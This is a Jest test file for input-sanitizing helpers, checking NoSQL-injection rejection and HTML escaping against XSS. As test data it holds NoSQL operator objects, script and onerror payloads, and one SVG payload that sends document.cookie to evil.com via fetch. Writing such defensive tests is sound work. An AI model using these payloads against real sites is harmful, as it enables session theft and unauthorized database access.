const { sanitizeString, escapeHtml } = require("../helpers");

// ======================================================================
// sanitizeString()
// ======================================================================
// Purpose: Prevent NoSQL injection by rejecting non-string values.
// Returns the string value as-is, or null for objects/arrays/numbers/etc.
// ======================================================================

describe("sanitizeString()", () => {
  // ── String inputs ─────────────────────────────────────────────────

  test("returns the same string for a plain string", () => {
    expect(sanitizeString("hello")).toBe("hello");
  });

  test("returns the same string for an email-like string", () => {
    expect(sanitizeString("user@example.com")).toBe("user@example.com");
  });

  test("returns the same string for an empty string", () => {
    expect(sanitizeString("")).toBe("");
  });

  test("returns the same string for a string with special characters", () => {
    expect(sanitizeString("test!@#$%^&*()")).toBe("test!@#$%^&*()");
  });

  // ── Non-string inputs (NoSQL injection vectors) ──────────────────

  test("returns null for an object (NoSQL $ne injection)", () => {
    expect(sanitizeString({ $ne: "" })).toBeNull();
  });

  test("returns null for an object (NoSQL $gt injection)", () => {
    expect(sanitizeString({ $gt: "" })).toBeNull();
  });

  test("returns null for an object (NoSQL $regex injection)", () => {
    expect(sanitizeString({ $regex: ".*" })).toBeNull();
  });

  test("returns null for a nested object", () => {
    expect(sanitizeString({ email: { $ne: "" } })).toBeNull();
  });

  test("returns null for an array", () => {
    expect(sanitizeString(["admin"])).toBeNull();
  });

  test("returns null for a number", () => {
    expect(sanitizeString(12345)).toBeNull();
  });

  test("returns null for null", () => {
    expect(sanitizeString(null)).toBeNull();
  });

  test("returns null for undefined", () => {
    expect(sanitizeString(undefined)).toBeNull();
  });

  test("returns null for boolean true", () => {
    expect(sanitizeString(true)).toBeNull();
  });

  test("returns null for boolean false", () => {
    expect(sanitizeString(false)).toBeNull();
  });
});

// ======================================================================
// escapeHtml()
// ======================================================================
// Purpose: Prevent XSS by escaping HTML-special characters.
// Escapes: & " ' < >
// ======================================================================

describe("escapeHtml()", () => {
  // ── No special characters ─────────────────────────────────────────

  test("returns the same string when there are no special characters", () => {
    expect(escapeHtml("Hello, world!")).toBe("Hello, world!");
  });

  test("returns the same string for plain email", () => {
    expect(escapeHtml("user@example.com")).toBe("user@example.com");
  });

  // ── Individual character escaping ─────────────────────────────────

  test("escapes & to &amp;", () => {
    expect(escapeHtml("a & b")).toBe("a &amp; b");
  });

  test("escapes < to &lt;", () => {
    expect(escapeHtml("<script>")).toBe("&lt;script&gt;");
  });

  test("escapes > to &gt;", () => {
    expect(escapeHtml("5 > 3")).toBe("5 &gt; 3");
  });

  test("escapes double quotes to &quot;", () => {
    expect(escapeHtml('He said "hello"')).toBe("He said &quot;hello&quot;");
  });

  test("escapes single quotes to &#x27;", () => {
    expect(escapeHtml("It's a test")).toBe("It&#x27;s a test");
  });

  // ── Combined / real-world XSS payloads ────────────────────────────

  test("escapes a full HTML injection payload", () => {
    const payload = '<img src=x onerror=alert("XSS")>';
    const expected =
      "&lt;img src=x onerror=alert(&quot;XSS&quot;)&gt;";
    expect(escapeHtml(payload)).toBe(expected);
  });

  test("escapes a script tag injection", () => {
    const payload = "<script>alert('xss')</script>";
    const expected =
      "&lt;script&gt;alert(&#x27;xss&#x27;)&lt;/script&gt;";
    expect(escapeHtml(payload)).toBe(expected);
  });

  test("neutralizes HTML context by escaping < and > characters", () => {
    const payload = '<svg onload="fetch(\'https://evil.com/steal?cookie=\'+document.cookie)">';
    const result = escapeHtml(payload);
    // The < and > are escaped, breaking any HTML tag context
    expect(result).not.toContain("<svg");
    expect(result).not.toContain("</svg");
    expect(result).toContain("&lt;svg");
    expect(result).toContain("&gt;");
    // Quotes are escaped, preventing attribute breakout
    expect(result).toContain("&quot;");
    expect(result).toContain("&#x27;");
    // The onload and fetch keywords remain as plain text (not executable)
    expect(result).toContain("onload");
    expect(result).toContain("fetch");
  });

  test("escapes a double-quote attribute breakout", () => {
    const payload = '"><script>alert(1)</script>';
    const expected =
      "&quot;&gt;&lt;script&gt;alert(1)&lt;/script&gt;";
    expect(escapeHtml(payload)).toBe(expected);
  });

  // ── Non-string inputs ─────────────────────────────────────────────

  test("returns empty string for null", () => {
    expect(escapeHtml(null)).toBe("");
  });

  test("returns empty string for undefined", () => {
    expect(escapeHtml(undefined)).toBe("");
  });

  test("returns empty string for a number", () => {
    expect(escapeHtml(42)).toBe("");
  });

  test("returns empty string for an object", () => {
    expect(escapeHtml({ foo: "bar" })).toBe("");
  });
});
